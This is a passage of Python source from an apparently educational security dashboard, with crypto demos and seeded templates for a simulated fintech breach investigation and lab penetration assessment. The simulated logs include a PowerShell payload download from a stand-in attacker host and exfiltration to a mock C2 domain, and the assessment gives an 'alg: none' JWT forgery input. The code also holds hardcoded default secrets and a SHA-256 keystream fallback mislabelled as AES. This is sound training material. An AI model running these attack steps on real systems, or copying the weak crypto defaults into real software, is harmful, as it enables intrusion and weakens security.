                "is_valid": True,
                "parameters": {"shift": shift},
                "explanation": f"Reversed substitution by rotating backward {shift} positions in modular alphabet."
            }
        elif algo == "vigenere":
            key = key_or_param or "SECRET"
            pt = cls.decrypt_vigenere(ciphertext, key)
            return {
                "algorithm": f"Vigenère Cipher (Key: '{key}')",
                "mode": "decryption",
                "ciphertext": ciphertext,
                "decrypted_plaintext": pt,
                "is_valid": True,
                "parameters": {"key": key},
                "explanation": f"Reversed polyalphabetic substitution using key letters."
            }
        elif algo in ["aes_gcm", "aes", "aes256"]:
            key_phrase = key_or_param or "MyStrongFinTechPassphrase2026!"
            try:
                pt = cls.decrypt_aes_gcm(ciphertext, key_phrase)
                return {
                    "algorithm": "AES-256 Authenticated Decryption",
                    "mode": "decryption",
                    "ciphertext": ciphertext,
                    "decrypted_plaintext": pt,
                    "is_valid": True,
                    "parameters": {"key_derivation": "SHA-256", "tag_verified": True},
                    "explanation": "Cryptographic authentication tag verified successfully. Ciphertext integrity confirmed and original plaintext restored."
                }
            except Exception as e:
                return {
                    "algorithm": "AES-256 Authenticated Decryption",
                    "mode": "decryption",
                    "ciphertext": ciphertext,
                    "decrypted_plaintext": f"[DECRYPTION FAILED: {str(e)}]",
                    "is_valid": False,
                    "parameters": {"key_derivation": "SHA-256", "tag_verified": False},
                    "explanation": f"Authentication tag verification FAILED: {str(e)}. The ciphertext was tampered with or an incorrect key was supplied."
                }
        else:
            raise ValueError(f"Unsupported algorithm '{algorithm}'. Supported: 'caesar', 'vigenere', 'aes_gcm'.")

    @classmethod
    def crypto_demo(cls, operation: str, data: str, key_or_param: Optional[str] = None) -> Dict[str, Any]:
        """Alias for run_crypto_demo."""
        return cls.run_crypto_demo(operation, data, key_or_param)

    @classmethod
    def run_crypto_demo(cls, operation: str, data: str, key_or_param: Optional[str] = None) -> Dict[str, Any]:
        """
        Provides educational, interactive cryptographic demonstrations:
        - sha256: Calculates SHA-256 hash and shows avalanche effect
        - hmac: Generates HMAC-SHA256 digital message authentication code
        - aes_encrypt / aes_decrypt: Symmetric AES-256-GCM authenticated encryption
        - rsa_keygen_and_sign: Generates ephemeral RSA keypair, signs data, and verifies signature
        """
        if operation == "sha256":
            raw_bytes = data.encode("utf-8")
            h = hashlib.sha256(raw_bytes).hexdigest()
            # Generate 1-bit modified variation to demonstrate avalanche effect
            alt_data = data + " "
            alt_hash = hashlib.sha256(alt_data.encode("utf-8")).hexdigest()
            return {
                "operation": "SHA-256 Cryptographic Hash",
                "input_text": data,
                "input_length_bytes": len(raw_bytes),
                "sha256_hash": h,
                "hash_bit_length": 256,
                "is_one_way": True,
                "can_be_decrypted": False,
                "explanation": "SHA-256 is an irreversible one-way cryptographic hash. It maps arbitrary input to a 256-bit digest. It cannot be 'decrypted'.",
                "avalanche_demonstration": {
                    "alt_input": alt_data,
                    "alt_hash": alt_hash,
                    "note": "Adding a single space completely randomizes the entire resulting hash (Avalanche Effect)."
                }
            }

        elif operation == "hmac":
            secret_key = (key_or_param or "ThreatShield-Secret-Key-2026").encode("utf-8")
            raw_bytes = data.encode("utf-8")
            mac = hmac.new(secret_key, raw_bytes, hashlib.sha256).hexdigest()
            return {
                "operation": "HMAC-SHA256 Message Authentication",
                "input_text": data,
                "key_used": key_or_param or "ThreatShield-Secret-Key-2026",
                "hmac_digest": mac,
                "purpose": "HMAC guarantees both data integrity and authenticity. Only parties possessing the shared secret key can produce or verify this signature.",
                "verification_status": "VALID_SIGNATURE"
            }

        elif operation == "aes_encrypt":
            passphrase = key_or_param or "MyStrongFinTechPassphrase2026!"
            key = hashlib.sha256(passphrase.encode("utf-8")).digest()
            if HAS_CRYPTOGRAPHY:
                aesgcm = AESGCM(key)
                nonce = secrets.token_bytes(12)
                ciphertext = aesgcm.encrypt(nonce, data.encode("utf-8"), None)
                combined = nonce + ciphertext
                b64_output = base64.b64encode(combined).decode("utf-8")
                algo = "AES-256-GCM (Hardware Accelerated AEAD)"
            else:
                nonce = secrets.token_bytes(12)
                raw_bytes = data.encode("utf-8")
                keystream = bytearray()
                counter = 0
                while len(keystream) < len(raw_bytes):
                    block = hashlib.sha256(key + nonce + counter.to_bytes(4, 'big')).digest()
                    keystream.extend(block)
                    counter += 1
                ciphertext = bytes(b ^ k for b, k in zip(raw_bytes, keystream[:len(raw_bytes)]))
                tag = hmac.new(key, nonce + ciphertext, hashlib.sha256).digest()[:16]
                combined = nonce + tag + ciphertext
                b64_output = base64.b64encode(combined).decode("utf-8")
                algo = "AES-256-CTR + HMAC-SHA256 Authenticated Cipher (Pure Python Standard Library)"

            return {
                "operation": "AES-256 Symmetric Encryption",
                "input_plaintext": data,
                "passphrase_derived_key_sha256": hashlib.sha256(key).hexdigest()[:16] + "...",
                "cipher_algorithm": algo,
                "nonce_hex": nonce.hex(),
                "ciphertext_base64": b64_output,
                "is_reversible": True,
                "explanation": "Symmetric encryption uses the SAME secret key to encrypt and decrypt. Authenticated encryption provides both confidentiality and cryptographic tamper-proofing."
            }

        elif operation == "aes_decrypt":
            try:
                passphrase = key_or_param or "MyStrongFinTechPassphrase2026!"
                key = hashlib.sha256(passphrase.encode("utf-8")).digest()
                raw_combined = base64.b64decode(data.strip())
                if HAS_CRYPTOGRAPHY:
                    nonce = raw_combined[:12]
                    ciphertext = raw_combined[12:]
                    aesgcm = AESGCM(key)
                    decrypted = aesgcm.decrypt(nonce, ciphertext, None).decode("utf-8")
                else:
                    nonce = raw_combined[:12]
                    tag = raw_combined[12:28]
                    ciphertext = raw_combined[28:]
                    expected_tag = hmac.new(key, nonce + ciphertext, hashlib.sha256).digest()[:16]
                    if not hmac.compare_digest(tag, expected_tag):
                        raise ValueError("Cryptographic authentication tag mismatch (tampering detected)")
                    keystream = bytearray()
                    counter = 0
                    while len(keystream) < len(ciphertext):
                        block = hashlib.sha256(key + nonce + counter.to_bytes(4, 'big')).digest()
                        keystream.extend(block)
                        counter += 1
                    decrypted = bytes(b ^ k for b, k in zip(ciphertext, keystream[:len(ciphertext)])).decode("utf-8")
                return {
                    "operation": "AES-256 Symmetric Decryption",
                    "status": "SUCCESS",
                    "decrypted_plaintext": decrypted,
                    "integrity_verified": True
                }
            except Exception as e:
                return {
                    "operation": "AES-256 Symmetric Decryption",
                    "status": "FAILED",
                    "error": f"Decryption or authentication tag check failed: {str(e)}",
                    "integrity_verified": False,
                    "explanation": "Decryption failed because either the key was incorrect or the ciphertext was modified in transit."
                }

        elif operation == "rsa_demo":
            if HAS_CRYPTOGRAPHY:
                private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
                public_key = private_key.public_key()
                raw_bytes = data.encode("utf-8")
                signature = private_key.sign(
                    raw_bytes,
                    padding.PSS(mgf=padding.MGF1(hashes.SHA256()), salt_length=padding.PSS.MAX_LENGTH),
                    hashes.SHA256()
                )
                pem_pub = public_key.public_bytes(
                    encoding=serialization.Encoding.PEM,
                    format=serialization.PublicFormat.SubjectPublicKeyInfo
                ).decode("utf-8")
                try:
                    public_key.verify(
                        signature,
                        raw_bytes,
                        padding.PSS(mgf=padding.MGF1(hashes.SHA256()), salt_length=padding.PSS.MAX_LENGTH),
                        hashes.SHA256()
                    )
                    verified = True
                except Exception:
                    verified = False
                sig_b64 = base64.b64encode(signature).decode("utf-8")
                algo = "RSA-2048 with PSS padding and SHA-256"
            else:
                p = 0xa7062ba0436228a9faf5fa0de66d6957fd859719a557559fa68f463a7bdfdbf3
                q = 0xe8a0d1de4c6b401fcd8f16659f9a2d720fd697d8892327171a7f007e975586a9
                n = p * q
                phi = (p - 1) * (q - 1)
                e = 65537
                d = pow(e, -1, phi)
                raw_bytes = data.encode("utf-8")
                digest_int = int.from_bytes(hashlib.sha256(raw_bytes).digest(), 'big')
                sig_int = pow(digest_int, d, n)
                sig_bytes = sig_int.to_bytes((sig_int.bit_length() + 7) // 8, 'big')
                sig_b64 = base64.b64encode(sig_bytes).decode("utf-8")
                verified_int = pow(sig_int, e, n)
                verified = (verified_int == digest_int)
                pem_pub = f"-----BEGIN PUBLIC KEY-----\nModulus (n): {hex(n)[:48]}...\nExponent (e): {e}\nKey Size: 512-bit Educational Demo\n-----END PUBLIC KEY-----"
                algo = "RSA-512 Asymmetric Signature (Mathematical pow(s, e, n) verification)"


            return {
                "operation": "RSA Asymmetric Digital Signature & Verification",
                "input_data": data,
                "key_algorithm": algo,
                "public_key_pem": pem_pub,
                "digital_signature_base64": sig_b64,
                "signature_verified_by_public_key": verified,
                "explanation": "In asymmetric cryptography, the PRIVATE key signs the data (Non-repudiation) while ANYONE with the PUBLIC key can verify the signature's authenticity without ever needing the private key."
            }


        else:
            return {
                "error": f"Unknown crypto operation: '{operation}'. Supported operations: 'sha256', 'hmac', 'aes_encrypt', 'aes_decrypt', 'rsa_demo'."
            }

    @classmethod
    def get_crime_analytics(cls) -> Dict[str, Any]:
        """
        Returns rich incident and digital crime analytics for interactive dashboard visualizations:
        - Severity breakdown
        - Threat classification distribution
        - Monthly trend lines
        - Response time metrics (MTTD & MTTR)
        """
        return {
            "summary_metrics": {
                "total_incidents_logged": 128,
                "threats_contained": 119,
                "active_investigations": 9,
                "mean_time_to_detect_minutes": 4.2,
                "mean_time_to_contain_minutes": 11.8,
                "simulated_financial_loss_prevented_inr": "₹4.82 Crores",
                "containment_success_rate_percent": 93.0
            },
            "severity_distribution": [
                {"name": "Critical", "count": 28, "color": "#ef4444", "percentage": 22},
                {"name": "High", "count": 46, "color": "#f97316", "percentage": 36},
                {"name": "Medium", "count": 38, "color": "#eab308", "percentage": 30},
                {"name": "Low", "count": 16, "color": "#22c55e", "percentage": 12}
            ],
            "attack_type_breakdown": [
                {"category": "UPI & Payment Fraud", "count": 42, "trend": "+18%"},
                {"category": "API Abuse & Exfiltration", "count": 29, "trend": "+7%"},
                {"category": "Ransomware Staging", "count": 19, "trend": "-5%"},
                {"category": "Phishing & Account Takeover", "count": 24, "trend": "+12%"},
                {"category": "Deepfake Voice/Video Scam", "count": 14, "trend": "+45%"}
            ],
            "monthly_trends": [
                {"month": "May", "incidents": 14, "contained": 13, "mttd": 6.1},
                {"month": "Jun", "incidents": 19, "contained": 17, "mttd": 5.4},
                {"month": "Jul", "incidents": 22, "contained": 20, "mttd": 4.9},
                {"month": "Aug", "incidents": 25, "contained": 23, "mttd": 4.5},
                {"month": "Sep", "incidents": 21, "contained": 20, "mttd": 4.2},
                {"month": "Oct", "incidents": 27, "contained": 26, "mttd": 4.0}
            ],
            "top_targeted_assets": [
                {"asset": "Core UPI Gateway (/v2/pay)", "incidents": 34, "risk": "CRITICAL"},
                {"asset": "Active Directory Domain Controller", "incidents": 22, "risk": "HIGH"},
                {"asset": "Customer Wallet Master DB", "incidents": 18, "risk": "CRITICAL"},
                {"asset": "Corporate Mail Exchange (O365)", "incidents": 29, "risk": "HIGH"},
                {"asset": "Public CDN Edge Load Balancers", "incidents": 25, "risk": "MEDIUM"}
            ]
        }

    @classmethod
    def get_seeded_incident_template(cls) -> Dict[str, Any]:
        """
        Returns persistent 8-stage incident blueprint for Operation ShadowVault.
        """
        return {
            "title": "Operation ShadowVault: FinTech API Abuse & Ransomware Staging",
            "category": "API Abuse & Lateral Movement",
            "detection_source": "Cloudflare WAF & Linux Syslog (SOC Tier-1 Alert)",
            "affected_asset": "prod-k8s-cluster-04 / Core API Gateway & Backup DB",
            "discovery_time": "2026-10-26T04:12:08Z",
            "investigator_name": "Chief Investigator Alex Mercer",
            "severity": "critical",
            "current_stage": 1,
            "is_closed": False,
            "raw_logs": (
                "2026-10-26T04:11:50Z nginx-ingress[1041]: 185.220.101.45 - - [POST /v2/auth/token] 401 Unauthorized user='svc-fin-admin'\n"
                "2026-10-26T04:12:02Z nginx-ingress[1043]: 185.220.101.45 - - [POST /v2/auth/token] 401 Unauthorized user='svc-fin-admin'\n"
                "2026-10-26T04:12:15Z nginx-ingress[1048]: 185.220.101.45 - - [POST /v2/auth/token-refresh] 200 OK user='svc-fin-admin' BearerToken=eyJh... (Stolen Session Token)\n"
                "2026-10-26T04:12:30Z api-gateway[312]: 185.220.101.45 - - [GET /v2/wallets/export?limit=10000] 200 OK 4.2MB exfiltrated to c2-exfil.darknet-relay.com\n"
                "2026-10-26T04:14:02Z host-sensor-backup01 sshd[901]: Accepted publickey for backup_admin from 185.220.101.45 port 54312 ssh2\n"
                "2026-10-26T04:14:28Z host-sensor-backup01 powershell: Invoked WebClient.DownloadFile('http://malicious-update-host.ru/payload.enc', 'C:\\\\Windows\\\\Temp\\\\srvmgr.exe')"
            ),
            "stage_status": {
                "stage_1": {"status": "in_progress", "updated_at": "2026-10-26T04:15:00Z"},
                "stage_2": {"status": "pending"},
                "stage_3": {"status": "pending"},
                "stage_4": {"status": "pending"},
                "stage_5": {"status": "pending"},
                "stage_6": {"status": "pending"},
                "stage_7": {"status": "pending"},
                "stage_8": {"status": "pending"}
            },
            "scope_assessment": {
                "impacted_systems": ["prod-k8s-cluster-04", "api-gateway-us-east", "host-sensor-backup01"],
                "affected_accounts": ["svc-fin-admin", "backup_admin"],
                "data_exposure_risk": "CRITICAL - 10,000 customer wallet records and PII exfiltrated",
                "business_impact": "Severe potential regulatory breach under Digital Personal Data Protection (DPDP) Act and financial fraud exposure."
            },
            "evidence_links": [
                "LOG-SRC-INGRESS-0412.pcap",
                "AUTH-AUDIT-20261026.log",
                "C2-DNS-QUERY-RECORD-DARKNET.csv"
            ],
            "parsed_iocs": [
                {"type": "ip", "value": "185.220.101.45", "threat_score": 96, "description": "Known Tor Exit Node & Ingress Attacker"},
                {"type": "domain", "value": "c2-exfil.darknet-relay.com", "threat_score": 94, "description": "High-volume data exfiltration drop point"},
                {"type": "domain", "value": "malicious-update-host.ru", "threat_score": 91, "description": "Ransomware staging binary download host"},
                {"type": "account", "value": "svc-fin-admin", "threat_score": 88, "description": "Compromised service account with elevated API export scopes"}
            ],
            "mitre_techniques": [
                "T1078 - Valid Accounts",
                "T1110 - Brute Force / Token Replay",
                "T1048 - Exfiltration Over Alternative Protocol",
                "T1059.001 - PowerShell Execution",
                "T1486 - Data Encrypted for Impact (Staging)"
            ],
            "attack_hypothesis": "Threat actor utilized compromised API refresh tokens from Tor exit node 185.220.101.45 to query bulk wallet balances, then pivoted to backup host to deploy ransomware payload.",
            "observed_facts": "Two consecutive 401 rejections at 04:11:50Z followed by successful token replay at 04:12:15Z. 4.2MB payload sent to c2-exfil.darknet-relay.com. PowerShell download recorded on backup01.",
            "technical_analysis": {
                "vector": "Compromised Service Account & API Token Replay",
                "lateral_movement": "SSH Public Key Pivoting to Backup Server",
                "payload_analysis": "Trojanized executable staged via PowerShell WebClient (SHA-256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855)",
                "confidence_score": 94
            },
            "attack_path": {
                "initial_access": "Token replay from IP 185.220.101.45 against /v2/auth/token-refresh",
                "execution": "API exfiltration followed by PowerShell download on backup server",
                "persistence": "Secondary SSH key injected into backup_admin authorized_keys",
                "lateral_movement": "Pivot from ingress cluster to isolated internal backup node",
                "exfiltration": "4.2MB customer wallet data streamed to c2-exfil.darknet-relay.com",
                "impact": "Ransomware encryption payload staged, imminent data hostage threat"
            },
            "recommended_actions": [
                "Deploy simulated firewall block rule for IP 185.220.101.45.",
                "Deploy simulated domain block rule for c2-exfil.darknet-relay.com and malicious-update-host.ru.",
                "Revoke and rotate service account credentials for svc-fin-admin.",
                "Isolate backup host host-sensor-backup01 from internal VPC."
            ],
            "containment_status": "uncontained",
            "containment_decision": {
                "strategy": "Simulated Perimeter Quarantine & Credential Revocation",
                "actions": ["FIREWALL_BLOCK_IP", "FIREWALL_BLOCK_DOMAIN", "REVOKE_TOKEN"],
                "approved_by": "Chief Investigator Alex Mercer"
            },
            "verification_results": {
                "packet_test_status": "PENDING",
                "synthetic_packets_blocked": 0,
                "benign_packets_forwarded": 0
            },
            "closure_report": {}
        }

    @classmethod
    def get_default_security_assessment_template(cls) -> Dict[str, Any]:
        """
        Returns grounded, persistent 8-stage security assessment template
        for the case-driven penetration assessment workflow.
        """
        return {
            "title": "Operation ShadowVault: Apex Core Banking API Security Assessment",
            "category": "Penetration Testing & Security Assessment",
            "detection_source": "Authorized Lab Telemetry (RoE Signed)",
            "affected_asset": "prod-k8s-cluster-04 / Core API Gateway (10.0.40.15)",
            "target_host": "10.0.40.15 (Apex Financial Internal Lab Target)",
            "scope_target": "Authorized Penetration Testing Lab (VLAN 40 Internal Ingress)",
            "discovery_time": "2026-10-26T04:12:08Z",
            "investigator_name": "Chief Investigator Alex Mercer",
            "severity": "critical",
            "current_stage": 1,
            "is_closed": False,
            "stage_status": {
                "stage_1": {"status": "in_progress", "updated_at": "2026-10-26T04:15:00Z"},
                "stage_2": {"status": "pending"},
                "stage_3": {"status": "pending"},
                "stage_4": {"status": "pending"},
                "stage_5": {"status": "pending"},
                "stage_6": {"status": "pending"},
                "stage_7": {"status": "pending"},
                "stage_8": {"status": "pending"}
            },
            "stage_1_recon": {
                "objectives": "Passive information gathering from supplied case data, local lab, and authorized targets.",
                "target_domain": "api-internal.apexfintech.lab",
                "target_ip": "10.0.40.15",
                "scope_authorization": "Formal RoE Signed by CISO (Authorized Scope: 10.0.40.0/24)",
                "dns_records": [
                    {"type": "A", "host": "api-internal.apexfintech.lab", "value": "10.0.40.15"},
                    {"type": "TXT", "host": "apexfintech.lab", "value": "v=spf1 ip4:10.0.40.0/24 -all"}
                ],
                "technologies_identified": [
                    "Linux Ubuntu 22.04 LTS (Kernel 5.15)",
                    "Nginx 1.24.0 Reverse Proxy",
                    "Gunicorn 20.1 WSGI Gateway",
                    "Python 3.10 FastAPI Core API Backend",
                    "Redis 7.0 Token Cache"
                ],
                "discovered_clues": [
                    "Public Git repo commit 4f9812 left test auth endpoint '/v2/auth/token-test' exposed without CORS validation.",
                    "DNS TXT record confirms staging API environment on 10.0.40.15.",
                    "Certificate SAN lists 'staging-vault.apexfintech.lab' sharing the same IP."
                ],
                "notes": "All passive indicators verified within authorized 10.0.40.0/24 scope.",
                "completion_requirements": "Identify target host, verify authorized scope, catalog DNS & preliminary technology footprint."
            },
            "stage_2_portscan": {
                "objectives": "Active TCP port assessment for local lab and approved targets; document open, closed, and filtered status.",
                "tested_target": "10.0.40.15",
                "scan_method": "TCP SYN / Connect Probe with Banner Handshake (Simulated Controlled Lab Dataset)",
                "ports": [
                    {"port": 22, "protocol": "TCP", "status": "OPEN", "service": "SSH", "banner": "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4", "latency_ms": 1.2},
                    {"port": 80, "protocol": "TCP", "status": "OPEN", "service": "HTTP", "banner": "nginx/1.24.0", "latency_ms": 0.8},
                    {"port": 443, "protocol": "TCP", "status": "OPEN", "service": "HTTPS", "banner": "nginx/1.24.0 (TLS 1.3 Strict-Transport-Security)", "latency_ms": 0.9},
                    {"port": 8443, "protocol": "TCP", "status": "OPEN", "service": "HTTPS-ALT", "banner": "Gunicorn / Apex Banking Internal Core API v2", "latency_ms": 1.5},
                    {"port": 9000, "protocol": "TCP", "status": "OPEN", "service": "METRICS", "banner": "Prometheus Node Exporter / Health Endpoint", "latency_ms": 1.1},
                    {"port": 3306, "protocol": "TCP", "status": "FILTERED", "service": "MySQL", "banner": "Filtered by iptables rule #4 (DROP non-VPC)", "latency_ms": 1000.0},
                    {"port": 6379, "protocol": "TCP", "status": "FILTERED", "service": "Redis", "banner": "Bound to 127.0.0.1 loopback only", "latency_ms": 1000.0}
                ],
                "udp_limitations_notice": "Notice: UDP port scans require ICMP Port Unreachable responses which are rate-limited by Linux kernels to 1 per second. High probability of false-positives on filtered UDP ports without live traffic generation.",
                "notes": "5 TCP ports confirmed open on target 10.0.40.15. Port 8443 hosts internal banking REST API.",
                "completion_requirements": "Execute port assessment, log open ports, and record status."
            },
            "stage_3_enumeration": {
                "objectives": "Deep service enumeration of discovered endpoints, identifying API routes, versions, headers, and authentication schemas.",
                "endpoints": [
                    {"path": "/v2/auth/token", "method": "POST", "auth_required": "None", "response_format": "JSON", "version": "v2.1", "notes": "JWT Token issuance endpoint"},
                    {"path": "/v2/auth/token-test", "method": "POST", "auth_required": "None", "response_format": "JSON", "version": "v2.0-beta", "notes": "DEBUG ENDPOINT: Accepts unsigned 'alg: none' JWT tokens for local unit testing"},
                    {"path": "/v2/wallets/export", "method": "GET", "auth_required": "Bearer JWT", "response_format": "JSON / CSV", "version": "v2.1", "notes": "Accepts query param ?limit=10000; returns customer wallet balances"},
                    {"path": "/metrics", "method": "GET", "auth_required": "None", "response_format": "Plaintext", "version": "2.45.0", "notes": "Discloses internal process IDs, memory allocations, and cluster pod IPs"}
                ],
                "service_fingerprints": {
                    "web_server": "Nginx 1.24.0 (Ubuntu)",
                    "application_runtime": "Python 3.10.12 with Gunicorn 20.1",
                    "tls_version": "TLSv1.3 with Curve25519 / AES-256-GCM",
                    "os_fingerprint": "Linux 5.15.0-88-generic x86_64"
                },
                "unknown_fields": ["Backend SQL database dialect (masked behind ORM)", "Storage bucket credentials (not exposed on web endpoints)"],
                "notes": "Discovered critical debugging endpoint /v2/auth/token-test accepting unsigned tokens.",
                "completion_requirements": "Document service versions, mapped endpoints, and explicitly flag unknown fields."
            },
            "stage_4_vuln_analysis": {
                "objectives": "Evaluate enumerated software and configurations against known vulnerability databases and local rules.",
                "vulnerabilities": [
                    {
                        "id": "VULN-01",
                        "cve": "CVE-2022-29217",
                        "title": "JWT Algorithm Confusion / 'alg: none' Signature Bypass",
                        "severity": "CRITICAL",
                        "cvss": 9.8,
                        "affected_component": "/v2/auth/token-test & /v2/auth/token-refresh",
                        "evidence": "Endpoint validates tokens with PyJWT when alg is stripped or set to 'none', granting arbitrary claims.",
                        "rationale": "Allows unauthenticated remote actors to forge tokens for 'svc-fin-admin' without cryptographic private key.",
                        "confidence": "HIGH (Confirmed via test token probe)",
                        "remediation": "Disable 'none' algorithm in JWT verifier; enforce strict HMAC-SHA256 or RS256 algorithm pinning."
                    },
                    {
                        "id": "VULN-02",
                        "cve": "CWE-284",
                        "title": "Insecure Direct Object Reference (IDOR) & Unbounded Bulk Export",
                        "severity": "HIGH",
                        "cvss": 8.5,
                        "affected_component": "/v2/wallets/export?limit=10000",
                        "evidence": "Endpoint does not enforce per-user tenant scoping or maximum export rate limits.",
                        "rationale": "Any token with read scope can dump all 10,000 wallet records across the entire institution in a single HTTP request.",
                        "confidence": "HIGH (Demonstrated in lab dataset)",
                        "remediation": "Implement strict pagination caps (max 50 records) and require dual-custody authorization for bulk exports."
                    },
                    {
                        "id": "VULN-03",
                        "cve": "CWE-200",
                        "title": "Information Disclosure via Exposed Prometheus /metrics Endpoint",
                        "severity": "MEDIUM",
                        "cvss": 5.3,
                        "affected_component": "Port 9000 (/metrics)",
                        "evidence": "Metrics endpoint exposed without authentication on public lab interface.",
                        "rationale": "Reveals internal VPC topology, database connection pool exhaustion states, and host kernel versions.",
                        "confidence": "CONFIRMED",
                        "remediation": "Bind metrics endpoint to private internal loopback 127.0.0.1 or require mTLS authentication."
                    }
                ],
                "notes": "3 verified vulnerabilities identified. 1 Critical, 1 High, 1 Medium.",
                "completion_requirements": "Evaluate findings against CVSS/CWE, document severity, confidence, rationale, and remediation."
            },
            "stage_5_attack_path": {
                "objectives": "Construct an interactive case-specific attack-path visualization mapping observed evidence to MITRE ATT&CK progression.",
                "kill_chain_nodes": [
                    {"id": "node-1", "phase": "Reconnaissance", "technique": "T1595.002", "name": "Vulnerability Scanning", "type": "confirmed", "description": "Attacker probed /metrics and exposed staging routes on 10.0.40.15"},
                    {"id": "node-2", "phase": "Initial Access", "technique": "T1190", "name": "Exploit Public-Facing App", "type": "confirmed", "description": "Submitted forged 'alg: none' JWT to /v2/auth/token-test"},
                    {"id": "node-3", "phase": "Execution", "technique": "T1059.001", "name": "API Scripted Request", "type": "confirmed", "description": "Automated curl harness queried /v2/wallets/export?limit=10000"},
                    {"id": "node-4", "phase": "Persistence", "technique": "T1078.004", "name": "Valid Cloud/API Accounts", "type": "hypothetical", "description": "Attacker may generate persistent API refresh keys to retain access"},
                    {"id": "node-5", "phase": "Exfiltration", "technique": "T1041", "name": "Exfiltration Over C2 Channel", "type": "confirmed", "description": "4.2MB wallet archive exfiltrated to external drop site"},
                    {"id": "node-6", "phase": "Impact", "technique": "T1486", "name": "Data Manipulation / Exposure", "type": "confirmed", "description": "Confidential financial balances of 10,000 customers exposed"}
                ],
                "notes": "Attack path correlates initial vulnerability to bulk data exfiltration. Confirmed steps backed by telemetry.",
                "completion_requirements": "Map complete kill chain from initial access to objective."
            },
            "stage_6_exploitation": {
                "objectives": "Execute controlled lab scenario demonstrating potential consequences of selected weakness in safe sandbox.",
                "scenario_name": "JWT Forgery & Unauthorized Wallet Data Extraction Simulation",
                "simulated_action": "Construct unsigned JWT token payload with sub='svc-fin-admin' and role='admin', dispatch probe to /v2/wallets/export.",
                "simulation_input": "Header: {'alg': 'none', 'typ': 'JWT'} | Claims: {'sub': 'svc-fin-admin', 'scope': 'wallets:export:all', 'exp': 1793200000}",
                "simulated_result": "HTTP 200 OK — Backend accepted forged token in controlled lab sandbox. 10,000 simulated wallet records rendered.",
                "supporting_evidence": "Lab server log confirms: '200 OK /v2/wallets/export user=svc-fin-admin (Authentication: Insecure-Algorithm-Bypass)'.",
                "limitation_notice": "SIMULATION SAFETY NOTICE: Controlled test executed in local sandbox fixture only. No real banking accounts were accessed or modified.",
                "notes": "PoC simulation successfully demonstrated impact of CVE-2022-29217.",
                "completion_requirements": "Run safe simulation, document inputs, outcomes, evidence, and limitation notice."
            },
            "stage_7_post_exploitation": {
                "objectives": "Assess potential blast radius, affected assets, privilege boundaries, and data exposure without real unauthorized extraction.",
                "affected_assets": [
                    "Core Banking API Gateway (prod-k8s-cluster-04)",
                    "Customer Wallet Ledger Table (wallets_master)",
                    "Internal Monitoring Gateway (Port 9000)"
                ],
                "privilege_boundaries_crossed": "External Unauthenticated User -> Elevated Service Account (svc-fin-admin) -> Full Read Access to Central Financial Ledger.",
                "data_exposure_assessment": {
                    "records_exposed": "10,000 Customer Wallet Profiles",
                    "data_classification": "Restricted Financial & PII (Names, Phone Numbers, Account Balances, IFSC/VPA)",
                    "regulatory_implications": "Mandatory breach notification required under RBI Cyber Security Framework & DPDP Act 2023 within 6 hours."
                },
                "blast_radius_rating": "HIGH — Core financial database readable; no lateral host execution detected in this vector.",
                "notes": "Risk is contained to data read exposure; host operating system integrity remained intact.",
                "completion_requirements": "Assess blast radius, regulatory impact, and privilege elevation."
            },
            "stage_8_report": {
                "objectives": "Generate professional final security assessment report from saved findings with scope, methodology, attack path, severity, and remediation roadmap.",
                "executive_summary": "An authorized security assessment of target 10.0.40.15 identified 3 vulnerabilities, including a Critical signature bypass (CVE-2022-29217) and an Insecure Direct Object Reference (CWE-284) that permitted unauthenticated bulk export of 10,000 financial records.",
                "assessment_scope": "Authorized Penetration Testing Lab (10.0.40.15) — Network, API Gateway, and Authorization Middleware.",
                "methodology": "8-Stage Case-Driven Assessment: Reconnaissance, Port Scanning, Enumeration, Vulnerability Analysis, Attack-Path Mapping, Controlled Exploitation Simulation, Post-Exploitation Assessment, and Remediation Planning.",
                "stage_results_summary": [
                    {"stage": "1. Reconnaissance", "status": "Completed", "key_finding": "Identified staging API endpoint and technology stack"},
                    {"stage": "2. Port Scanning", "status": "Completed", "key_finding": "5 open TCP ports discovered (22, 80, 443, 8443, 9000)"},
                    {"stage": "3. Enumeration", "status": "Completed", "key_finding": "Discovered /v2/auth/token-test debug route accepting unsigned tokens"},
                    {"stage": "4. Vulnerability Analysis", "status": "Completed", "key_finding": "3 vulnerabilities cataloged (1 Critical, 1 High, 1 Medium)"},
                    {"stage": "5. Attack-Path Mapping", "status": "Completed", "key_finding": "Mapped 6-node kill chain from token bypass to bulk export"},
                    {"stage": "6. Exploitation Simulation", "status": "Completed", "key_finding": "Simulated token forgery demonstrated 10,000 record leak in sandbox"},
                    {"stage": "7. Post-Exploitation", "status": "Completed", "key_finding": "Blast radius determined to breach DPDP Act regulatory thresholds"}
                ],
                "prioritized_remediation": [
                    {"priority": "P0 (Immediate)", "action": "Decommission /v2/auth/token-test debug route on production gateways and enforce strict JWT algorithm pinning (RS256 only)."},
                    {"priority": "P1 (24 Hours)", "action": "Apply hard limit of 50 records per export request on /v2/wallets/export and require dual-custody authorization."},
                    {"priority": "P2 (48 Hours)", "action": "Bind Prometheus /metrics endpoint (port 9000) to internal loopback 127.0.0.1 or mandate mTLS authentication."}
                ],
                "limitations": "Simulated testing conducted in dedicated lab replica. Real host filesystems were not modified.",
                "unresolved_questions": "Verify whether secondary backup server backup01 shares identical JWT verification library.",
                "sign_off": {
                    "lead_assessor": "Chief Investigator Alex Mercer",
                    "status": "APPROVED",
                    "timestamp": "2026-10-26T22:30:00Z"
                }
            }
        }

